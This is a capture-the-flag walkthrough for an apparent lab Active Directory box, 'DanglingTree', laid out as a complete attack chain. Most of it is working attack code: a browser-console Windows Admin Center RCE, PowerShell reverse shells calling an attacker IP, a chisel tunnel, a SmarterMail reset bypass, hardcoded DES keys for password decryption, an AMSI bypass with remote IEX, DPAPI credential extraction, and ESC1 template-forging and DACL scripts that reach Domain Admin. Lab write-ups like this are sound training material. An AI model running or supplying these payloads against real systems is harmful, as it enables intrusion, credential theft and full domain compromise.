# DanglingTree

> **Placeholders** — substitute throughout:
> - `<target_ip>` — box IP
> - `<attacker_vpn_ip>` — your `tun0` address
> - `<anderson.w_pw>`, `<noah.b_pw>`, `<alex.o_pw>` — credentials you **recover** at each stage
> - `<svc_mail_newpw>`, `<jake.h_newpw>` — passwords **you choose** when resetting those accounts
> - `<noah.b_SID>`, `<CRED_BLOB>`, `<MK_GUID>`, `<ADMIN_SID>`, `<TEMPLATE_OID>`, `<DANGLING_TEMPLATE>` — values you **enumerate** on the box (commands provided in-line)
>
> Chosen passwords must satisfy AD complexity and must **not contain the username**.

---

## 0. Attacker-Box Prerequisites

```bash
# core tooling (skip any already installed)
sudo apt install -y netexec certipy-ad impacket-scripts smbclient rlwrap poppler-utils samba-common-bin

# python libs for the scripts (modern Kali needs --break-system-packages)
pip install --break-system-packages pycryptodome ldap3 impacket

mkdir -p ~/DanglingTree && cd ~/DanglingTree

# chisel (check https://github.com/jpillora/chisel/releases for the current tag if this 404s)
curl -sL https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz   | gunzip > chisel   && chmod +x chisel
curl -sL https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_windows_amd64.gz | gunzip > chisel.exe

# in-memory RunasCs (dodges the on-disk Defender signature)
curl -sL https://raw.githubusercontent.com/antonioCoco/RunasCs/master/Invoke-RunasCs.ps1 -o Invoke-RunasCs.ps1
```

Keep a file server running for the whole engagement:

```bash
python3 -m http.server 8000      # serves chisel.exe, Invoke-RunasCs.ps1
```

---

## 1. Find Open Ports and Services

```bash
nmap -p- --min-rate 10000 -T4 <target_ip> -oA allports
nmap -sV -sC -p 53,80,88,135,139,389,443,445,464,593,636,3268,3269,3389 <target_ip> -oA services
```

Windows **AD Domain Controller** (Server 2025): DNS, IIS (80/443), Kerberos, LDAP/LDAPS (signing required), SMB, RDP. Domain `danglingtree.htb`.

```bash
echo "<target_ip> dc.danglingtree.htb danglingtree.htb dc" | sudo tee -a /etc/hosts
```

Windows Admin Center (`6600`) and SmarterMail (`17017`) are firewalled from the VPN; both are reached later through the chain.

---

## 2. Enumerate Domain Users (SMB Guest RID-Brute)

```bash
nxc smb dc.danglingtree.htb -u 'guest' -p '' --rid-brute 10000
```

Yields users (`jake.h`, `svc_mail`, `noah.b`, `alex.o`, `anderson.w`), the PKI groups (`Cert_Managers`, `Helpdesk_Cert_Support`, `Template_Editors`, `DevOps_PKI`), and the `Windows Admin Center CredSSP` alias.

---

## 3. anderson.w Credentials from the IT Share

```bash
nxc smb dc.danglingtree.htb -u 'guest' -p '' --shares
mkdir -p loot && smbclient //dc.danglingtree.htb/IT -U 'guest%' -c 'recurse ON; prompt OFF; lcd loot; mget *'
pdftotext loot/Security/DanglingTree_RoE_Assessment.pdf - | grep -iE 'user|pass'
```

The Rules-of-Engagement PDF (Section 3) leaks `anderson.w`'s password → `<anderson.w_pw>`.

```bash
nxc smb dc.danglingtree.htb -u anderson.w -p '<anderson.w_pw>'
```

---

## 4. Windows Admin Center RCE (CVE-2026-26119)

WAC runs on **6600**. Browse and log in as `anderson.w`:

```bash
firefox https://dc.danglingtree.htb:6600 &
# login: anderson.w / <anderson.w_pw>
```

**Enable console paste first:** `about:config` → set `devtools.selfxss.count` to `100` → reload the WAC tab → F12 → Console.

Paste the function, press Enter, then call it (each `invokeWac` call is a fresh runspace — re-paste the definition after any reload):

```javascript
async function invokeWac(script) {
    const match = document.cookie.match(/(?:^|; )XSRF-TOKEN=([^;]+)/);
    if (!match) throw new Error("XSRF-TOKEN was not present");

    const response = await fetch(
        "/api/services/WinREST/PowerShell/nodes/dc/invokeCommand",
        {
            method: "POST",
            credentials: "same-origin",
            headers: {
                "Content-Type": "application/json; charset=UTF-8",
                "X-Xsrf-Token": decodeURIComponent(match[1]),
                "X-Ms-Sme-Module-Name": "msft.sme.shell",
                "X-Ms-Sme-Module-Version": "6.8.9"
            },
            body: JSON.stringify({
                properties: {
                    script,
                    command: "Get-WACSMServerConnectionStatus",
                    module: "Microsoft.SME.ServerManager",
                    state: "ready",
                    useInProcRunspace: false,
                    invokeMode: "Polling"
                }
            })
        }
    );

    const result = await response.json();
    if (!response.ok) throw new Error(JSON.stringify(result));
    return result;
}

const poc = await invokeWac("whoami; hostname");
poc.results;
// ["danglingtree\\anderson.w", "dc"]
```

**(Optional) full interactive shell as anderson.w** — listener `nc -lvnp 4444`, set `callbackHost`, run (this `await` hangs the tab, expected):

```javascript
const callbackHost = "<attacker_vpn_ip>";
const callbackPort = 4444;

const reverseShell = `
$client = New-Object System.Net.Sockets.TCPClient('${callbackHost}', ${callbackPort});
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535 | ForEach-Object { 0 };
while (($count = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
    $command = (New-Object Text.ASCIIEncoding).GetString($bytes, 0, $count);
    $output = Invoke-Expression $command 2>&1 | Out-String;
    $prompt = $output + 'PS ' + (Get-Location).Path + '> ';
    $send = [Text.Encoding]::ASCII.GetBytes($prompt);
    $stream.Write($send, 0, $send.Length);
    $stream.Flush();
}
$client.Close();
`;

await invokeWac(reverseShell);
```

All subsequent WAC steps use `invokeWac(...)` and read `.results`.

---

## 5. Chisel Tunnel to the Internal SmarterMail

Attacker (keep `:8000` running; add a chisel server — port 443 needs root):

```bash
cd ~/DanglingTree && sudo ./chisel server -p 443 --reverse
```

Launch chisel on the DC via `invokeWac` (forwards localhost:17017 back to you):

```javascript
(await invokeWac("cd C:\\Windows\\Temp; curl.exe http://<attacker_vpn_ip>:8000/chisel.exe -o chisel.exe; Start-Process -WindowStyle Hidden chisel.exe -ArgumentList 'client <attacker_vpn_ip>:443 R:17017:127.0.0.1:17017'; 'up'")).results
```

Confirm (chisel dies intermittently — if `000`, re-run the line above):

```bash
curl -s http://127.0.0.1:17017/ -o /dev/null -w "%{http_code}\n"   # 302
```

---

## 6. SmarterMail Auth Bypass (CVE-2026-23760)

The anonymous `force-reset-password` endpoint ignores the old password for admin accounts. Reset `svc_mail` to a password you choose, then authenticate:

```bash
curl -s http://127.0.0.1:17017/api/v1/auth/force-reset-password \
  -H 'Content-Type: application/json' \
  --data '{"IsSysAdmin":true,"OldPassword":"unused","Username":"svc_mail","NewPassword":"<svc_mail_newpw>","ConfirmPassword":"<svc_mail_newpw>"}'; echo

curl -s http://127.0.0.1:17017/api/v1/auth/authenticate-user \
  -H 'Content-Type: application/json' \
  --data '{"username":"svc_mail","password":"<svc_mail_newpw>"}'; echo
```

The JWT carries `"role":[...,"SysAdmin","PrimarySysAdmin"]`.

---

## 7. Volume Mounts RCE → Shell as svc_mail

```bash
firefox http://127.0.0.1:17017/interface/root &
# login: svc_mail / <svc_mail_newpw>
rlwrap nc -lvnp 4445      # listener (separate terminal)
```

**Settings → Volume Mounts → New** → **Mount Path** `C:\Windows\Temp\mailmount` (must not exist) → **Volume Mount Command** (swap `ATTACKER_IP`) → **Save** ("failed to mount" is expected; the command already ran):

```powershell
powershell -nop -w hidden -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4445);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($bytes,0,$i);$r=(iex $d 2>&1|Out-String);$sb=$r+'PS '+(pwd).Path+'> ';$se=([Text.Encoding]::ASCII).GetBytes($sb);$stream.Write($se,0,$se.Length);$stream.Flush()};$client.Close()"
```

Lands a shell as `danglingtree\svc_mail`.

---

## 8. Recover noah.b Password (Reversible DES)

In the svc_mail shell:

```powershell
Get-ChildItem C:\ -Filter *.bak -Recurse -ErrorAction SilentlyContinue
type C:\SmarterMail\Domains\danglingtree.htb.bak\Users\noah.b\settings.json
```

Decrypt the `password_encrypted` value with `smdes.py` (two hardcoded DES key/IV pairs from `CryptographyHelper` in `SmarterMail.Standard.dll`):

```python
#!/usr/bin/env python3
# smdes.py - decrypt a SmarterMail password_encrypted value
# usage: python3 smdes.py <password_encrypted_value>
# requires: pip install --break-system-packages pycryptodome
import sys
from base64 import b64decode
from Crypto.Cipher import DES
from Crypto.Util.Padding import unpad

KEYMAPS = {
    "keymap1": (bytes([125,113,232,233,160,34,123,208]), bytes([224,222,8,14,29,138,139,223])),
    "keymap2": (bytes([180,63,132,209,16,180,233,145]), bytes([1,216,174,230,73,173,146,39])),
}

def main():
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} <password_encrypted_value>"); sys.exit(1)
    ct = b64decode(sys.argv[1])
    for name,(key,iv) in KEYMAPS.items():
        try:
            print(f"[+] {name}: {unpad(DES.new(key,DES.MODE_CBC,iv).decrypt(ct),8).decode(errors='replace')}")
        except Exception:
            pass

if __name__ == "__main__":
    main()
```

```bash
python3 smdes.py '<password_encrypted_from_settings.json>'   # keymap2 line = <noah.b_pw>
nxc smb dc.danglingtree.htb -u noah.b -p '<noah.b_pw>'
```

---

## 9. noah.b → alex.o (DPAPI Credential Manager)

noah.b has no WinRM/RDP and svc_mail is not admin, so run as noah.b with in-memory `Invoke-RunasCs` (on-disk `RunasCs.exe` is Defender-quarantined; IEX is AMSI-blocked, so patch AMSI first). Driven through `invokeWac`; **each call re-loads the module** (fresh runspace).

**9a. User flag + stored cred + DPAPI file names + SID:**

```javascript
(await invokeWac("try{[Ref].Assembly.GetType('System.Management.Automation.'+'AmsiUtils').GetField('amsiInit'+'Failed','NonPublic,Static').SetValue($null,$true)}catch{}; IEX(New-Object Net.WebClient).DownloadString('http://<attacker_vpn_ip>:8000/Invoke-RunasCs.ps1'); Invoke-RunasCs -Username noah.b -Password '<noah.b_pw>' -LogonType 2 -Command 'cmd /c type C:\\Users\\noah.b\\Desktop\\user.txt & echo --- & whoami /user & echo --- & cmdkey /list & echo ---CREDS--- & dir /a /b C:\\Users\\noah.b\\AppData\\Roaming\\Microsoft\\Credentials & echo ---PROT--- & dir /a /b /s C:\\Users\\noah.b\\AppData\\Roaming\\Microsoft\\Protect' | Out-String")).results
```

Record from the output: the **user flag**, noah.b **SID** → `<noah.b_SID>`, the credential blob filename under `Credentials\` → `<CRED_BLOB>`, and the masterkey GUID under `Protect\<noah.b_SID>\` → `<MK_GUID>`.

**9b. Base64 the two files out** (certutil-encode into noah.b's home, which she can read back — `C:\Windows\Temp` cross-session ACLs deny reads):

```javascript
// credential blob
(await invokeWac("try{[Ref].Assembly.GetType('System.Management.Automation.'+'AmsiUtils').GetField('amsiInit'+'Failed','NonPublic,Static').SetValue($null,$true)}catch{}; IEX(New-Object Net.WebClient).DownloadString('http://<attacker_vpn_ip>:8000/Invoke-RunasCs.ps1'); Invoke-RunasCs -Username noah.b -Password '<noah.b_pw>' -LogonType 2 -Command 'cmd /c certutil -f -encode C:\\Users\\noah.b\\AppData\\Roaming\\Microsoft\\Credentials\\<CRED_BLOB> C:\\Users\\noah.b\\c.b64 >nul & type C:\\Users\\noah.b\\c.b64' | Out-String")).results
```

```javascript
// masterkey
(await invokeWac("try{[Ref].Assembly.GetType('System.Management.Automation.'+'AmsiUtils').GetField('amsiInit'+'Failed','NonPublic,Static').SetValue($null,$true)}catch{}; IEX(New-Object Net.WebClient).DownloadString('http://<attacker_vpn_ip>:8000/Invoke-RunasCs.ps1'); Invoke-RunasCs -Username noah.b -Password '<noah.b_pw>' -LogonType 2 -Command 'cmd /c certutil -f -encode C:\\Users\\noah.b\\AppData\\Roaming\\Microsoft\\Protect\\<noah.b_SID>\\<MK_GUID> C:\\Users\\noah.b\\m.b64 >nul & type C:\\Users\\noah.b\\m.b64' | Out-String")).results
```

**9c. On Kali**, paste each block, strip the certutil headers, decode, decrypt:

```bash
cat > c.b64 <<'EOF'
<paste credential base64 incl. BEGIN/END CERTIFICATE lines>
EOF
cat > m.b64 <<'EOF'
<paste masterkey base64 incl. BEGIN/END CERTIFICATE lines>
EOF
python3 dpapi_decrypt.py --cred c.b64 --mk m.b64 --sid '<noah.b_SID>' --password '<noah.b_pw>'
# -> [+] Username: alex.o  /  [+] Password: <alex.o_pw>
```

`dpapi_decrypt.py` strips the certutil headers, decodes, and drives `impacket-dpapi`:

```python
#!/usr/bin/env python3
# dpapi_decrypt.py - decode certutil/base64 DPAPI blobs and decrypt the credential
# usage: python3 dpapi_decrypt.py --cred c.b64 --mk m.b64 --sid <SID> --password <pw>
# requires: impacket (impacket-dpapi on PATH, or dpapi.py)
import argparse, base64, os, re, shutil, subprocess, sys, tempfile

def find_dpapi():
    for cand in ("impacket-dpapi","dpapi.py"):
        p = shutil.which(cand)
        if p: return [p]
    for cand in ("/usr/share/doc/python3-impacket/examples/dpapi.py","/usr/local/bin/dpapi.py"):
        if os.path.exists(cand): return [sys.executable, cand]
    sys.exit("[-] impacket-dpapi / dpapi.py not found. Install impacket.")

def to_bin(path, out):
    data = open(path,"rb").read()
    if data[:4] in (b"\x02\x00\x00\x00", b"\x01\x00\x00\x00"):
        open(out,"wb").write(data); return
    text = "".join(l for l in data.decode(errors="replace").splitlines() if "CERTIFICATE" not in l.upper())
    open(out,"wb").write(base64.b64decode(text))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cred", required=True); ap.add_argument("--mk", required=True)
    ap.add_argument("--sid", required=True);  ap.add_argument("--password", required=True)
    a = ap.parse_args()
    dpapi = find_dpapi(); tmp = tempfile.mkdtemp()
    cb, mb = os.path.join(tmp,"cred.bin"), os.path.join(tmp,"mk.bin")
    to_bin(a.cred, cb); to_bin(a.mk, mb)
    print("[*] Decrypting masterkey ...")
    out = subprocess.run(dpapi+["masterkey","-file",mb,"-sid",a.sid,"-password",a.password],
                         capture_output=True,text=True).stdout
    m = re.search(r"Decrypted key:\s*(0x[0-9a-fA-F]+)", out)
    if not m: print(out); sys.exit("[-] masterkey decryption failed - check --sid/--password")
    key = m.group(1); print(f"[+] Masterkey: {key}")
    print("[*] Decrypting credential ...")
    cred = subprocess.run(dpapi+["credential","-file",cb,"-key",key],capture_output=True,text=True).stdout
    print(cred)
    um = re.search(r"Username\s*:\s*(.+)", cred); pm = re.findall(r"Unknown\s*:\s*(.+)", cred)
    if um: print(f"[+] Username: {um.group(1).strip()}")
    if pm: print(f"[+] Password: {pm[-1].strip()}")

if __name__ == "__main__":
    main()
```

Manual equivalent:

```bash
grep -v CERTIFICATE c.b64 | base64 -d > cred.bin
grep -v CERTIFICATE m.b64 | base64 -d > mk.bin
impacket-dpapi masterkey  -file mk.bin  -sid '<noah.b_SID>' -password '<noah.b_pw>'   # copy "Decrypted key: 0x..."
impacket-dpapi credential -file cred.bin -key 0x<decrypted_masterkey>
```

> If `impacket-dpapi` isn't on PATH: `/usr/share/doc/python3-impacket/examples/dpapi.py` (or `locate dpapi.py`).

```bash
nxc smb dc.danglingtree.htb -u alex.o -p '<alex.o_pw>'
```

---

## 10. alex.o → jake.h (ForceChangePassword)

alex.o holds `ForceChangePassword` over jake.h. Pick `<jake.h_newpw>` that does **not** contain "jake":

```bash
net rpc password jake.h '<jake.h_newpw>' -U "danglingtree.htb/alex.o%<alex.o_pw>" -S dc.danglingtree.htb
nxc smb dc.danglingtree.htb -u jake.h -p '<jake.h_newpw>'
```

---

## 11. ADCS ESC1 via a Dangling Template

jake.h has `CREATE_CHILD` on the template/OID containers but cannot publish. The CA still references deleted templates with no backing object — recreate one with the exact name.

**11a. Find a dangling template name and a reusable orphaned OID:**

```bash
# names the CA references vs. template objects that exist — the name present only in the first list is <DANGLING_TEMPLATE>
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://dc.danglingtree.htb -D 'jake.h@danglingtree.htb' -w '<jake.h_newpw>' \
  -b 'CN=danglingtree-DC-CA,CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb' \
  certificateTemplates | grep -i certificateTemplates | sort
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://dc.danglingtree.htb -D 'jake.h@danglingtree.htb' -w '<jake.h_newpw>' \
  -b 'CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb' \
  '(objectClass=pKICertificateTemplate)' cn | grep -i '^cn:' | sort

# grab an existing msPKI-Cert-Template-OID to reuse as <TEMPLATE_OID> (any valid, unique numeric OID works)
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://dc.danglingtree.htb -D 'jake.h@danglingtree.htb' -w '<jake.h_newpw>' \
  -b 'CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb' \
  '(objectClass=msPKI-Enterprise-Oid)' msPKI-Cert-Template-OID | grep -i 'msPKI-Cert-Template-OID'
```

**11b. Create the dangling template as ESC1** with `esc1.py` — clones `User`, flips `ENROLLEE_SUPPLIES_SUBJECT` + Client Auth, no manager approval:

```python
#!/usr/bin/env python3
# esc1.py - recreate a dangling template as ESC1 (clone User, flip ENROLLEE_SUPPLIES_SUBJECT)
# usage: python3 esc1.py --dc <fqdn> -d <domain> -u <user> -p <pw> --template <name> --oid <numeric_oid>
# requires: pip install --break-system-packages ldap3
import argparse, ssl, sys
from ldap3 import Server, Connection, Tls, ALL

CLONE = ['flags','revision','pKIDefaultKeySpec','pKIKeyUsage','pKIMaxIssuingDepth',
 'pKICriticalExtensions','pKIExpirationPeriod','pKIOverlapPeriod','pKIDefaultCSPs',
 'msPKI-RA-Signature','msPKI-Private-Key-Flag','msPKI-Minimal-Key-Size',
 'msPKI-Template-Schema-Version','msPKI-Template-Minor-Revision','nTSecurityDescriptor']

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--dc", required=True); ap.add_argument("-d","--domain", required=True)
    ap.add_argument("-u","--user", required=True); ap.add_argument("-p","--password", required=True)
    ap.add_argument("--template", required=True); ap.add_argument("--oid", required=True)
    ap.add_argument("--clone", default="User")
    a = ap.parse_args()
    base = ",".join("DC="+x for x in a.domain.split("."))
    tc = f"CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,{base}"
    src, newdn = f"CN={a.clone},{tc}", f"CN={a.template},{tc}"
    nt = f"{a.domain.split('.')[0]}\\{a.user}"
    c = Connection(Server(a.dc,use_ssl=True,tls=Tls(validate=ssl.CERT_NONE),get_info=ALL),
                   user=nt,password=a.password,authentication="NTLM",auto_bind=True)
    print(f"[+] Bound as {nt}")
    c.search(src,"(objectClass=*)",search_scope="BASE",attributes=["*"])
    if not c.response: sys.exit(f"[-] cannot read clone source {src}")
    raw = c.response[0]["raw_attributes"]
    attrs = {k:raw[k] for k in CLONE if k in raw and raw[k]}
    attrs["objectClass"] = [b"top", b"pKICertificateTemplate"]
    attrs["displayName"] = [a.template.encode()]
    attrs["msPKI-Cert-Template-OID"] = [a.oid.encode()]
    attrs["msPKI-Certificate-Name-Flag"] = [b"1"]          # ENROLLEE_SUPPLIES_SUBJECT
    attrs["msPKI-Enrollment-Flag"] = [b"0"]                # no manager approval
    attrs["pKIExtendedKeyUsage"] = [b"1.3.6.1.5.5.7.3.2"]  # Client Authentication
    attrs["msPKI-Certificate-Application-Policy"] = [b"1.3.6.1.5.5.7.3.2"]
    c.add(newdn, attributes=attrs)
    print(f"[add] {c.result['description']} {c.result.get('message','')}")

if __name__ == "__main__":
    main()
```

```bash
python3 esc1.py --dc dc.danglingtree.htb -d danglingtree.htb \
  -u jake.h -p '<jake.h_newpw>' --template <DANGLING_TEMPLATE> --oid <TEMPLATE_OID>
# expect: [add] success
```

**11c. Fix the DACL** with `fixacl.py` — the cloned SD is stripped on create; jake.h is Owner (WriteDacl), so grant Authenticated Users enroll:

```python
#!/usr/bin/env python3
# fixacl.py - grant Authenticated Users (S-1-5-11) Full Control on the template (as Owner)
# usage: python3 fixacl.py --dc <fqdn> -d <domain> -u <user> -p <pw> --template <name>
# requires: pip install --break-system-packages ldap3 impacket
import argparse, ssl, sys
from ldap3 import Server, Connection, Tls, ALL, MODIFY_REPLACE
from ldap3.protocol.microsoft import security_descriptor_control
from impacket.ldap import ldaptypes

def allow_ace(sid, mask):
    ace = ldaptypes.ACE(); ace["AceType"] = ldaptypes.ACCESS_ALLOWED_ACE.ACE_TYPE; ace["AceFlags"] = 0
    d = ldaptypes.ACCESS_ALLOWED_ACE(); d["Mask"] = ldaptypes.ACCESS_MASK(); d["Mask"]["Mask"] = mask
    d["Sid"] = ldaptypes.LDAP_SID(); d["Sid"].fromCanonical(sid); ace["Ace"] = d; return ace

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--dc", required=True); ap.add_argument("-d","--domain", required=True)
    ap.add_argument("-u","--user", required=True); ap.add_argument("-p","--password", required=True)
    ap.add_argument("--template", required=True); ap.add_argument("--grant-sid", default="S-1-5-11")
    a = ap.parse_args()
    base = ",".join("DC="+x for x in a.domain.split("."))
    dn = f"CN={a.template},CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,{base}"
    nt = f"{a.domain.split('.')[0]}\\{a.user}"
    c = Connection(Server(a.dc,use_ssl=True,tls=Tls(validate=ssl.CERT_NONE),get_info=ALL),
                   user=nt,password=a.password,authentication="NTLM",auto_bind=True)
    print(f"[+] Bound as {nt}")
    ctrl = security_descriptor_control(sdflags=0x04)   # DACL only
    c.search(dn,"(objectClass=*)",search_scope="BASE",attributes=["nTSecurityDescriptor"],controls=ctrl)
    if not c.response: sys.exit(f"[-] cannot read {dn}")
    sd = ldaptypes.SR_SECURITY_DESCRIPTOR(data=c.response[0]["raw_attributes"]["nTSecurityDescriptor"][0])
    sd["Dacl"].aces.append(allow_ace(a.grant_sid, 0x000F01FF))   # Full Control
    c.modify(dn, {"nTSecurityDescriptor":[(MODIFY_REPLACE,[sd.getData()])]}, controls=ctrl)
    print(f"[dacl] {c.result['description']} {c.result.get('message','')}")

if __name__ == "__main__":
    main()
```

```bash
python3 fixacl.py --dc dc.danglingtree.htb -d danglingtree.htb \
  -u jake.h -p '<jake.h_newpw>' --template <DANGLING_TEMPLATE>
# expect: [dacl] success

certipy-ad find -u jake.h@danglingtree.htb -p '<jake.h_newpw>' -dc-ip <target_ip> -stdout -vulnerable 2>/dev/null | grep -iA3 '<DANGLING_TEMPLATE>'
```

**11d. Get the Administrator SID** for the strong-mapping bypass:

```bash
nxc ldap dc.danglingtree.htb -u jake.h -p '<jake.h_newpw>' --query "(sAMAccountName=Administrator)" "objectSid"
# -> <ADMIN_SID>  (ends in -500)
```

**11e. Request the cert** — `-sid` beats Server 2025 strong mapping. CertSvc RPC is flaky and the CA cache needs ~30-60s after `esc1.py`, so loop (ignore `UNSUPPORTED`/timeout and keep going; stop on success):

```bash
sudo net time set -S dc.danglingtree.htb
for i in $(seq 1 25); do
  certipy-ad req -u jake.h@danglingtree.htb -p '<jake.h_newpw>' -dc-ip <target_ip> \
    -ca danglingtree-DC-CA -template <DANGLING_TEMPLATE> \
    -upn administrator@danglingtree.htb -sid '<ADMIN_SID>' -out administrator 2>&1 | tee /tmp/r.txt
  grep -q "Saved certificate and private key" /tmp/r.txt && break
  sleep 8
done
```

Produces `administrator.pfx` (`[*] Certificate object SID is '<ADMIN_SID>'`).

---

## 12. Domain Admin and Root Flag

PKINIT fails on this box due to aggressive clock drift (hypervisor time-sync). Authenticate the cert over **Schannel LDAP** (no Kerberos), grant jake.h DA, then read the flag over **NTLM** (no timestamp):

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip <target_ip> -ldap-shell
```

In the `# ` shell:

```text
add_user_to_group jake.h "Domain Admins"
exit
```

```bash
nxc smb dc.danglingtree.htb -u jake.h -p '<jake.h_newpw>' -x "type C:\Users\Administrator\Desktop\root.txt"
```

```text
[+] danglingtree.htb\jake.h:<jake.h_newpw> (Pwn3d!)
<root_flag>
```

> **NT-hash / PKINIT alternative:** stop VM time-sync so the clock holds, then PKINIT works —
> `sudo vmware-toolbox-cmd timesync disable` (VMware) or stop `vboxadd-service` (VirtualBox); set the clock from
> `nmap -p445 --script smb2-time dc.danglingtree.htb` with `sudo date -u -s "<DC UTC>"`; then
> `certipy-ad auth -pfx administrator.pfx` and `impacket-secretsdump -k -no-pass administrator@dc.danglingtree.htb`.

---

## Gotchas (why a blind run stalls)

- **WAC** is browser/console work — enable paste (`devtools.selfxss.count`), define `invokeWac` then call it, re-define after any reload.
- **Chisel** dies intermittently — re-run the `invokeWac` launcher until `127.0.0.1:17017` returns `302`.
- **noah.b execution**: `RunasCs.exe` is Defender-quarantined and IEX is AMSI-blocked — use the AMSI-patch + in-memory `Invoke-RunasCs` in §9; `schtasks /ru` and `Start-Process -Credential` both fail (non-admin / session-0). The AMSI patch is the string-split `amsiInitFailed` trick; if a patched box flags it, substitute a current AMSI bypass.
- **DPAPI temp files**: encode into noah.b's **home**, not `C:\Windows\Temp` (cross-session ACLs deny reads).
- **ADCS ordering**: `esc1.py` → `fixacl.py` → request. Before `fixacl.py` you'll see `TEMPLATE_DENIED`; for ~30-60s after `esc1.py` you'll see `UNSUPPORTED` (CA cache) — the loop rides both out. You **must** pass `-sid` or PKINIT fails strong mapping.
- **Clock skew**: one `net time set` won't hold (hypervisor re-syncs); the Schannel-LDAP + NTLM path in §12 sidesteps Kerberos entirely.

---

## Cleanup

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip <target_ip> -ldap-shell
#  remove_user_from_group jake.h "Domain Admins"
# then delete the CN=<DANGLING_TEMPLATE> object you created.
```

---

# Attack Chain

```text
SMB Guest RID-Brute → IT Share RoE PDF (anderson.w) →
Windows Admin Center RCE (CVE-2026-26119) → Chisel Tunnel to SmarterMail →
SmarterMail Auth Bypass (CVE-2026-23760) → Volume Mounts RCE (svc_mail) →
Reversible-DES Mailbox Password (noah.b) → User Flag →
DPAPI Credential Manager Decryption (alex.o) → ForceChangePassword (jake.h) →
Dangling-Template ESC1 + SID strong-mapping bypass → Administrator Certificate →
Schannel LDAP → Domain Admin → Root Flag
```